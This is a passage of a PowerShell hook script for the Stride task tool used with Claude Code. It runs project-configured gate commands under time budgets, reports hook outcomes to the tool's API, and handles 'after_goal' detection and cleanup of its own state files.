    # GLOBAL $HookName (so the after_goal reuse of this function stays
    # inert), emits nothing on stdout, and never throws.
    Invoke-FinalizeAfterDoing

    # (W3280) Before the first command: the started hook outcome, when this run
    # reports at all. Foreground, bounded, before the section budget starts,
    # and nothing reaches this function's output.
    try { $null = Start-StrideHookOutcome -Section $Section } catch { }

    $secCompletedCmds = @()
    # Parallel to $secCompletedCmds: one object per successful command holding
    # its tail-truncated stdout/stderr, folded into the success JSON's
    # commands_output array (D65). Keeps passing-gate output off Console.Error
    # so Claude Code does not render it under a false "PreToolUse:Bash hook
    # error" label.
    $secCmdOutputs = @()
    $secStartTime = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    # (W1455) Millisecond wall clock for duration_ms reporting; the seconds
    # clock above stays the budget-bookkeeping source.
    $secStartMs = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    $secCmdIndex = 0
    $secCmdTotal = $secCmdList.Count
    # (W1454) Section-level budget: each command gets the REMAINING budget so
    # the whole section can never exceed its documented table value.
    $secBudget = Resolve-SectionBudget -Section $Section

    foreach ($execTrimmed in $secCmdList) {
        # (W3189) A heartbeat between commands, never before the first; it
        # posts only when the last post is over 60 s old, in a child process,
        # and never touches this hook's output or exit code.
        if ($secCmdIndex -gt 0) { try { $null = Invoke-StrideHeartbeat -Activity $Section } catch { } }
        $secStdoutFile = [System.IO.Path]::GetTempFileName()
        $secStderrFile = [System.IO.Path]::GetTempFileName()

        try {
            $secTimedOut = $false
            $secCmdExit = 0
            $secElapsed = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds() - $secStartTime
            $secRemainingSec = $secBudget - $secElapsed

            if ($secRemainingSec -le 0) {
                # Earlier commands consumed the whole section budget — do not
                # start this one.
                $secTimedOut = $true
                $secCmdExit = 124
                Set-Content -Path $secStderrFile -Value "${secBudget}s section budget exhausted before this command started" -Encoding UTF8 -NoNewline
            } else {
                # ProcessStartInfo.ArgumentList passes each element as an exact
                # argv entry on every platform. Start-Process -ArgumentList must
                # NOT be used here: it joins the elements into a single string,
                # which .NET on Unix re-splits on whitespace, so a multi-word
                # command reaches bash -c mangled and its output is lost.
                $secPsi = [System.Diagnostics.ProcessStartInfo]::new()
                $secPsi.FileName = 'bash'
                $secPsi.ArgumentList.Add('-c')
                $secPsi.ArgumentList.Add($execTrimmed)
                $secPsi.RedirectStandardOutput = $true
                $secPsi.RedirectStandardError = $true
                $secPsi.UseShellExecute = $false
                $secPsi.WorkingDirectory = (Get-Location).Path
                # (W1453) Re-add empty-valued keys the Process env block cannot
                # hold, so user commands see them defined-but-empty per the
                # hook-execution.md contract (prevents ${VAR?} / set -u aborts).
                foreach ($emptyKey in $script:StrideEmptyEnvKeys) {
                    $secPsi.Environment[$emptyKey] = ''
                }
                $proc = [System.Diagnostics.Process]::Start($secPsi)
                # Drain both pipes concurrently: a synchronous ReadToEnd on
                # stdout would deadlock if the child fills the stderr pipe
                # buffer (~64KB) while its stdout is still open — gate commands
                # like `mix compile` can emit that much warning text.
                $secOutTask = $proc.StandardOutput.ReadToEndAsync()
                $secErrTask = $proc.StandardError.ReadToEndAsync()
                # (W1454) Bounded wait on the remaining section budget. On
                # expiry, Kill($true) terminates the ENTIRE process tree so a
                # hung command's children cannot keep running with the
                # exported env, then synthesize the conventional exit 124.
                if (-not $proc.WaitForExit([int]($secRemainingSec * 1000))) {
                    $secTimedOut = $true
                    try { $proc.Kill($true) } catch { }
                    $proc.WaitForExit()
                }
                # Bounded drain: the pipes close when the tree is killed; the
                # 5s guard covers a detached grandchild holding a pipe open.
                $secProcStdout = if ($secOutTask.Wait(5000)) { $secOutTask.Result } else { '' }
                $secProcStderr = if ($secErrTask.Wait(5000)) { $secErrTask.Result } else { '' }
                Set-Content -Path $secStdoutFile -Value $secProcStdout -Encoding UTF8 -NoNewline
                Set-Content -Path $secStderrFile -Value $secProcStderr -Encoding UTF8 -NoNewline
                $secCmdExit = if ($secTimedOut) { 124 } else { $proc.ExitCode }
            }

            if ($secCmdExit -eq 0) {
                $secCompletedCmds += $execTrimmed
                # Do NOT write the passing command's output to Console.Error:
                # Claude Code renders any hook stderr under a red
                # "PreToolUse:Bash hook error" label even on exit 0 (D65).
                # Instead capture a tail-truncated copy — same -50 cap as the
                # failure path below — into $secCmdOutputs, folded into the
                # success JSON's commands_output array so agents keep visibility.
                $secOkStdout = ''
                $secOkStderr = ''
                if (Test-Path $secStdoutFile) {
                    # @() guards against $null (empty file) under StrictMode.
                    $allLines = @(Get-Content $secStdoutFile -Encoding UTF8)
                    if ($allLines.Count -gt 50) { $allLines = $allLines[-50..-1] }
                    $secOkStdout = $allLines -join "`n"
                }
                if (Test-Path $secStderrFile) {
                    $allLines = @(Get-Content $secStderrFile -Encoding UTF8)
                    if ($allLines.Count -gt 50) { $allLines = $allLines[-50..-1] }
                    $secOkStderr = $allLines -join "`n"
                }
                $secCmdOutputs += [ordered]@{
                    command = $execTrimmed
                    stdout  = $secOkStdout
                    stderr  = $secOkStderr
                }
            } else {
                $secCmdStdout = ''
                $secCmdStderr = ''
                if (Test-Path $secStdoutFile) {
                    # @() coerces $null (empty file) into an empty array so
                    # .Count is safe under Set-StrictMode -Version Latest.
                    $allLines = @(Get-Content $secStdoutFile -Encoding UTF8)
                    if ($allLines.Count -gt 50) { $allLines = $allLines[-50..-1] }
                    $secCmdStdout = $allLines -join "`n"
                }
                if (Test-Path $secStderrFile) {
                    $allLines = @(Get-Content $secStderrFile -Encoding UTF8)
                    if ($allLines.Count -gt 50) { $allLines = $allLines[-50..-1] }
                    $secCmdStderr = $allLines -join "`n"
                }
                Remove-Item -Force $secStdoutFile, $secStderrFile -ErrorAction SilentlyContinue

                $secRemainingCmds = @()
                if (($secCmdIndex + 1) -lt $secCmdTotal) {
                    $secRemainingCmds = $secCmdList[($secCmdIndex + 1)..($secCmdTotal - 1)]
                }

                # (D234) The duration is computed HERE, before the failure
                # branch emits. Previously it was only computed further down on
                # the success path — so the one path that emitted a duration was
                # the one whose output the agent cannot read, and the readable
                # path carried none at all. Mirrors the bash twin.
                $secFailDurationMs = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds() - $secStartMs
                if ($secFailDurationMs -lt 0) { $secFailDurationMs = 0 }
                # (W3280) The failed outcome goes out before this hook returns
                # its failure: the command line only, never its output.
                try {
                    $null = Complete-StrideHookOutcome -Section $Section -DurationMs $secFailDurationMs -Failed `
                        -TimedOut ([bool]$secTimedOut) -Command $execTrimmed
                } catch { }

                $failureResult = [ordered]@{
                    hook              = $Section
                    status            = 'failed'
                    failed_command    = $execTrimmed
                    command_index     = $secCmdIndex
                    exit_code         = $secCmdExit
                    timed_out         = [bool]$secTimedOut
                    budget_seconds    = $secBudget
                    stdout            = $secCmdStdout
                    stderr            = $secCmdStderr
                    commands_completed = $secCompletedCmds
                    commands_remaining = $secRemainingCmds
                    duration_ms        = $secFailDurationMs
                }
                # (D228) after_goal only: carry the PostToolUse context field so
                # a failed goal push is not silent. The field is added at
                # CONSTRUCTION here because this script writes the JSON straight
                # to the host stream and then returns — there is no post-hoc
                # augmentation point like the bash twin has. Other sections are
                # untouched: before_review already propagates as a non-zero
                # script exit, so it needs no help being noticed.
                if ($Section -eq 'after_goal') {
                    $failureResult['hookSpecificOutput'] = [ordered]@{
                        hookEventName    = 'PostToolUse'
                        additionalContext = (Get-AfterGoalFailureContext)
                    }
                }
                # Write JSON directly to the host stdout stream rather than
                # via the function's output pipeline — otherwise the caller's
                # $primaryRc = Invoke-StrideSection ... assignment captures
                # the JSON alongside the int `return`, producing an array
                # and breaking the `-ne 0` check on every success path.
                $failureJson = ($failureResult | ConvertTo-Json -Depth 5 -Compress)
                Write-HookResult -Hook $Section -Json $failureJson
                # (D238) Buffered, not written. stdout must carry exactly ONE
                # JSON document; Emit-HookStdout below is the single writer.
                $script:PendingSections += ,$failureJson

                if ($secTimedOut) {
                    [Console]::Error.WriteLine("Stride $Section hook command $($secCmdIndex + 1)/$($secCmdTotal) timed out after ${secBudget}s budget: $execTrimmed")
                } else {
                    [Console]::Error.WriteLine("Stride $Section hook failed on command $($secCmdIndex + 1)/$($secCmdTotal): $execTrimmed")
                }
                if ($secCmdStderr) { [Console]::Error.WriteLine($secCmdStderr) }

                return 2
            }
        } finally {
            Remove-Item -Force $secStdoutFile, $secStderrFile -ErrorAction SilentlyContinue
        }

        $secCmdIndex++
    }

    # (W2102/D255) Close the owned-commit delta. Gated on H0 being set, so a
    # section that never started records nothing and the retry begins a fresh
    # window. An unresolvable HEAD (no commits yet) also records nothing.
    if ($HookName -eq 'after_doing' -and $script:SnapOwnedH0) {
        try {
            $h1 = (& git -C $ProjectDir rev-parse HEAD 2>$null)
            if ($LASTEXITCODE -eq 0 -and $h1) {
                $script:SnapOwnedH1 = ([string]$h1).Trim()
                $script:SnapOwnedLoopRan = $true
            }
        } catch { }
    }

    # Per-file diff snapshot PUT — no-op outside after_doing (gates on the
    # GLOBAL $HookName, so calling this for "after_goal" does not retrigger).
    # (W1095) This is the REFRESH of the early pre-loop upload — keep it: the
    # gate's commands may rewrite the snapshot, and this re-uploads the
    # final state.
    Invoke-FinalizeAfterDoing

    $secEndTime = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    $secDuration = $secEndTime - $secStartTime
    # (W1455) duration_ms is the hook-execution.md contract field; never
    # negative. duration_seconds is DEPRECATED — kept for one release for
    # any consumer still parsing it.
    $secDurationMs = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds() - $secStartMs
    if ($secDurationMs -lt 0) { $secDurationMs = 0 }
    # (W3280) Every command passed: the finished outcome.
    try { $null = Complete-StrideHookOutcome -Section $Section -DurationMs $secDurationMs } catch { }

    $successResult = [ordered]@{
        hook               = $Section
        status             = 'success'
        commands_completed = $secCompletedCmds
        commands_output    = $secCmdOutputs
        duration_ms        = $secDurationMs
        duration_seconds   = $secDuration
    }
    # See the failure-path note above: route JSON to the host stdout so it
    # is not captured by `$primaryRc = Invoke-StrideSection ...`.
    # Depth 6 so the commands_output array of objects serializes fully.
    # (D234) Persist BEFORE printing: stdout on the exit-0 path reaches the
    # transcript, not the model, so the file is the only channel the agent can
    # actually read this figure back from.
    $successJson = ($successResult | ConvertTo-Json -Depth 6 -Compress)
    Write-HookResult -Hook $Section -Json $successJson
    # (D238) Buffered, not written — see Emit-HookStdout.
    $script:PendingSections += ,$successJson

    return 0
}

# Detect an `after_goal` entry in the response's `hooks` array. Handles
# both Claude Code's wrapped form (`tool_response.stdout` is a JSON string
# whose body contains the response) and raw-API-JSON form. Returns $true
# when an entry with name == "after_goal" is found, $false otherwise.
# Mirrors stride-hook.sh:response_has_after_goal — both scripts must agree
# on detection so Windows + Unix agents behave identically (pitfall:
# behavioral drift between .sh and .ps1).
# Pure predicate on an ALREADY-resolved payload object: does it carry an
# after_goal hook entry? Single-sourced so Test-AfterGoalInResponse and
# Invoke-AfterGoalRouting share one detection (mirrors bash payload_has_after_goal).
function Test-PayloadHasAfterGoal {
    param($Payload)

    if ($null -eq $Payload) { return $false }
    if (-not ($Payload.PSObject.Properties.Name -contains 'hooks')) { return $false }
    if ($null -eq $Payload.hooks) { return $false }

    foreach ($entry in @($Payload.hooks)) {
        if ($entry -and ($entry.PSObject.Properties.Name -contains 'name') -and $entry.name -eq 'after_goal') {
            return $true
        }
    }

    return $false
}

function Test-AfterGoalInResponse {
    param([string]$InputJson)

    # (W1453/D118) The payload shapes and the canonical-file fast path live in
    # Get-ResponsePayload now — detection and env extraction must agree.
    Test-PayloadHasAfterGoal -Payload (Get-ResponsePayload -InputJson $InputJson)
}

# (D228) Mirrors the bash twin's after_goal_failure_context /
# report_after_goal_failure. A failing after_goal means `git push origin main`
# did not run, so the goal work is local only — while the server's grace-window
# worker marks the goal Done anyway, because it treats ABSENCE of a report as
# success and has no git access to know better.
function Get-AfterGoalFailureContext {
    $goal = $env:GOAL_IDENTIFIER
    if (-not $goal) { $goal = $env:GOAL_ID }
    if (-not $goal) { $goal = 'unknown' }
    return "Stride after_goal FAILED for goal $goal. The ``## after_goal`` section did not complete, so its ``git push origin main`` did NOT run — the goal work is committed LOCALLY ONLY. The server grace-window worker will still mark the goal Done; that is bookkeeping and pushes nothing. Verify with ``git log origin/main..main --oneline`` (expect empty) and push, or re-run the after_goal commands."
}

# Loud stderr notice plus a durable marker under .stride/ — already gitignored,
# already excluded from the diff snapshot, and not touched by the after_review
# cleanup block (which would delete a marker placed in the root state files).
function Write-AfterGoalUnresolved {
    $ctx = Get-AfterGoalFailureContext
    [Console]::Error.WriteLine("stride-hook: AFTER_GOAL UNRESOLVED — $ctx")
    try {
        $dir = Get-StrideDir
        if (-not (Test-Path $dir)) {
            New-Item -ItemType Directory -Path $dir -Force -ErrorAction Stop | Out-Null
        }
        $lines = @(
            'unresolved=yes'
            'pushed=no'
            "goal_id=$($env:GOAL_ID)"
            "goal_identifier=$($env:GOAL_IDENTIFIER)"
            "detail=$ctx"
        )
        $null = Write-StrideStateFile -Dest (Join-Path $dir 'after-goal-unresolved') -Text (($lines -join "`n") + "`n")
    } catch {
        # Best-effort — the stderr notice above already carries the report.
    }
}

# --- After-goal execution (shared by the D118 fast path and the D119 fresh call) ---
# Export GOAL_* from the given payload and run the local ## after_goal section as
# a blocking hook, restoring HOOK_NAME afterward. Centralised so both detection
# paths run the section identically — and, because Invoke-AfterGoalRouting calls
# exactly one path, exactly once (de-dup). Mirrors bash run_after_goal_section.
function Invoke-AfterGoalSection {
    param($Payload)
    $script:afterGoalRouted = $true
    Set-AfterGoalEnv -Payload $Payload
    $savedHookNameEnv = [System.Environment]::GetEnvironmentVariable('HOOK_NAME', 'Process')
    [System.Environment]::SetEnvironmentVariable('HOOK_NAME', 'after_goal', 'Process')
    # (D228) The exit code is still swallowed — deliberately, since the
    # completion call itself succeeded — but the failure is no longer silent:
    # the JSON carries the PostToolUse context (added in Invoke-StrideSection),
    # and the two channels below survive regardless of whether the harness
    # honours that field.
    $agRc = Invoke-StrideSection -Section 'after_goal'
    if ($agRc -ne 0) {
        Write-AfterGoalUnresolved
    } elseif ($script:LastSectionRanCommands) {
        # (D228) Clear only when the section actually RAN and passed. An empty
        # or absent ## after_goal also returns 0 without running anything, and
        # plugin mode ships exactly that empty fence — gating on the exit code
        # alone erased a real report after a mode swap.
        $agMarker = Join-Path (Get-StrideDir) 'after-goal-unresolved'
        if (Test-Path $agMarker) {
            Remove-Item -Force -LiteralPath $agMarker -ErrorAction SilentlyContinue
        }
    }
    [System.Environment]::SetEnvironmentVariable('HOOK_NAME', $savedHookNameEnv, 'Process')
}

# (D119) Reliability guarantee. Detect after_goal via a fresh, hook-initiated
# GET /api/tasks/:id/after_goal_status (W1613's compact endpoint). An HTTP call
# the hook makes itself is NOT subject to the Bash-tool output truncation that
# can gut the agent-handed /complete response, and needs zero agent cooperation.
# Runs ## after_goal from the endpoint's compact GOAL_* env when after_goal_armed
# is true. Best-effort: a missing prerequisite (TASK_ID/URL/token) or an
# unreachable / non-JSON endpoint degrades to a clean no-op — the server's grace-
# window worker still completes the goal. Never logs the token.
function Invoke-AfterGoalDetectionViaApi {
    $taskId = [System.Environment]::GetEnvironmentVariable('TASK_ID', 'Process')
    if (-not $taskId) { return }

    $auth = Read-HeartbeatAuth
    $apiBase = $auth.Url
    $token = $auth.Token
    if (-not $apiBase -or -not $token) { return }

    $resp = $null
    try {
        # (D277) No -SkipHttpErrorCheck, for the same reason as the upload
        # path — and this site was the worse of the two. Its catch frames every
        # failure as an unreachable endpoint, so on 5.1 the parameter never
        # bound, this returned early on EVERY run, and D119's after_goal
        # detection silently no-opped on the shipping host.
        $resp = Invoke-WebRequest `
            -Uri "$apiBase/api/tasks/$taskId/after_goal_status" `
            -Method Get `
            -Headers @{ Authorization = "Bearer $token" } `
            -UseBasicParsing -TimeoutSec 10 -MaximumRedirection 0 -ErrorAction Stop
    } catch {
        # A non-2xx from this endpoint is genuinely nothing to act on — there is
        # no armed goal to read — so returning is right. What changed is that we
        # now get here only for a real HTTP or transport error, never because a
        # parameter failed to bind.
        return
    }
    if ($null -eq $resp) { return }

    $status = $null
    try { $status = $resp.Content | ConvertFrom-Json } catch { return }
    if ($null -eq $status) { return }

    $armed = $false
    if (($status.PSObject.Properties.Name -contains 'after_goal_armed') -and $status.after_goal_armed) {
        $armed = $true
    }
    if (-not $armed) { return }

    # Wrap the endpoint's flat env into the after_goal-hook-entry shape
    # Set-AfterGoalEnv consumes; carry goal_id as data.parent_id so the GOAL_ID
    # parent-id fallback still applies if the env omits it.
    $envObj = if ($status.PSObject.Properties.Name -contains 'env') { $status.env } else { [PSCustomObject]@{} }
    $goalId = if ($status.PSObject.Properties.Name -contains 'goal_id') { $status.goal_id } else { $null }
    $payload = [PSCustomObject]@{
        hooks = @([PSCustomObject]@{ name = 'after_goal'; env = $envObj })
        data  = [PSCustomObject]@{ parent_id = $goalId }
    }

    Invoke-AfterGoalSection -Payload $payload
}

# --- After-goal routing (W504 / D118 / D119) ---
# Two mutually-exclusive paths so ## after_goal runs at most once:
#   * Fast path (D118): a resolved (complete) payload answers definitively —
#     armed runs the section; parseable-but-absent means definitively not armed.
#   * Reliability guarantee (D119): a $null payload (truncated/absent/unparseable
#     handed response) triggers the hook-initiated fresh call.
function Invoke-AfterGoalRouting {
    param($Payload)

    if ($null -ne $Payload) {
        if (Test-PayloadHasAfterGoal -Payload $Payload) { Invoke-AfterGoalSection -Payload $Payload }
        return
    }

    Invoke-AfterGoalDetectionViaApi
}

# (W1094 parity, ported in W1095) Verify-and-retry the changed_files upload
# before the primary before_review section runs — fresh PostToolUse budget;
# TASK_ID is in scope from the env cache. Self-gates on
# $HookName == 'before_review'; best-effort, never fails the hook.
try { Invoke-SelfHealChangedFilesUpload } catch { }

# (W3273) A successful claim reports {step: claim, state: finished} in the
# background, before the section runs; only a claim whose own response proved
# the task identity and carried a claim id. Never fatal, never on stdout.
if ($Phase -eq 'post' -and $HookName -eq 'before_doing' -and $script:TaskIdentityRefreshed -and
    $script:TaskClaimId) {
    try { Invoke-StrideStepClaim -TaskId $script:TaskOwnerId -ClaimId $script:TaskClaimId } catch { }
}

# --- Execute the primary hook ---
$primaryRc = Invoke-StrideSection -Section $HookName

# (D142) Capture TASK_BASE_REF only now — AFTER ## before_doing ran its
# `git pull` / branch checkout — so the base is the post-pull branch point.
# Runs even when the section failed: the claim already succeeded (PostToolUse
# cannot veto it) and a partially-run section still leaves HEAD more accurate
# than the pre-pull value. No-op for every other hook route.
try { Invoke-FinalizeBeforeDoing } catch { }

# (W2522) Download the claimed task's attachments only now, after the
# before_doing section finished, whatever it returned; only from a claim whose
# own response proved the task identity (D226). Never fatal, and nothing
# reaches stdout: the summary line goes to stderr. Mirrors stride-hook.sh.
if ($Phase -eq 'post' -and $HookName -eq 'before_doing' -and $script:TaskIdentityRefreshed -and
    $script:AttachmentTaskText) {
    try { $null = Invoke-TaskAttachmentDownload -TaskText $script:AttachmentTaskText } catch { }
}

# (D511) Stdout is one JSON document, so the warning joins the section's. The
# harness reads that JSON only when the hook exits 0, so a failed section also
# puts the line on stderr.
if ($script:ClaimWarningDue) {
    Add-ClaimWarningJson
    if ($primaryRc -ne 0) { [Console]::Error.WriteLine('stride-hook: ' + $script:StrideClaimWarning) }
}

if ($primaryRc -ne 0) {
    # (D238) Failure is always a single-section document — after_goal never runs
    # after a failed primary — so this is the exact shape that shipped before.
    Emit-HookStdout
    exit $primaryRc
}

# (W3273) The completion is about to go out and after_doing passed: complete
# started and the skipped events, read from the payload file only. Bounded by
# the 2-second limit and never fatal. $cpFile is the D484 guard's payload file.
if ($Phase -eq 'pre' -and $HookName -ceq 'after_doing' -and $StrideRoute.Endpoint -ceq 'complete') {
    try {
        $stRouteId = [string]$StrideRoute.TaskId
        if ($stRouteId -notmatch '^[0-9]{1,18}\z') { $stRouteId = '' }
        $stFile = if (Get-Variable -Name cpFile -ValueOnly -ErrorAction SilentlyContinue) { [string]$cpFile } else { '' }
        Invoke-StrideStepComplete -TaskId $stRouteId -PayloadFile $stFile
    } catch { }
}

# --- After-goal routing (W505 / mirrors stride-hook.sh W504 / D118 / D119) ---
# When completing the last child of a goal, run the local `## after_goal`
# section as a blocking hook. Detection prefers the handed response when it is
# complete (D118 fast path via the file-first $responsePayload) and otherwise
# falls back to a fresh, hook-initiated GET /api/tasks/:id/after_goal_status that
# is immune to harness truncation (D119 — the reliability guarantee).
# Invoke-AfterGoalRouting keeps the two paths mutually exclusive so the section
# runs at most once. Missing `## after_goal` in .stride.md is a clean no-op; the
# server's grace-window worker still covers goal completion when neither path
# can detect it. A non-zero section exit is surfaced via the structured JSON
# shape, never as a non-zero script exit (the primary curl already succeeded).
# (D220) Gate on the endpoint the router already resolved, never on the raw
# command text — a mention of a completion URL is not a completion call.
if ($Phase -eq 'post' -and
    ($StrideRoute.Endpoint -ceq 'complete' -or $StrideRoute.Endpoint -ceq 'mark_reviewed')) {
    Invoke-AfterGoalRouting -Payload $responsePayload
}

# Clean up env cache, per-file diff snapshot, and upload state after the
# final hook in the lifecycle (W1095 mirrors the bash after_review cleanup).
# after_goal piggy-backs on after_review's lifecycle when present, so this
# gate intentionally stays on $HookName == 'after_review'.
if ($HookName -eq 'after_review') {
    # (W1453) Keep the env cache when after_goal rode this response — the
    # agent still needs GOAL_ID from it for the follow-up
    # PATCH /api/tasks/:goal_id/after_goal. The next claim rewrites the cache.
    # (D289) THE ONE ENV-CACHE MUTATION THAT DOES NOT GO THROUGH THE GUARD, and
    # it is named here rather than left as a silent exception, because D289's
    # own reasoning ("an unguarded Remove-Item discards a concurrent write more
    # completely than any rewrite does") reaches it verbatim.
    #
    # Left unguarded deliberately. What it produces is an ABSENT cache, not an
    # older task's identity, so it is not the reversion vector the defect is
    # about: both cache-TASK_ID consumers no-op when TASK_ID is unset, and a
    # claim landing concurrently carries its own compare-and-swap, so it either
    # commits after this delete or is refused - never silently reverted. This is
    # also the lifecycle END of a task, where a cache is meant to stop existing.
    # A guard here would have to answer "unchanged since WHAT read?", and this
    # site performs no read to compare against.
    if (-not $afterGoalRouted) {
        Remove-Item -Force $EnvCache -ErrorAction SilentlyContinue
    }
    Remove-Item -Force (Join-Path $ProjectDir '.stride-changed-files.json') -ErrorAction SilentlyContinue
    Remove-Item -Force (Join-Path $ProjectDir '.stride-diff-upload-state') -ErrorAction SilentlyContinue
    Remove-Item -Force (Join-Path $ProjectDir '.stride-dirty-baseline') -ErrorAction SilentlyContinue
}

# (D238) The one and only stdout write on the success path, after after_goal
# routing has had its chance to contribute a second section.
Emit-HookStdout

exit 0
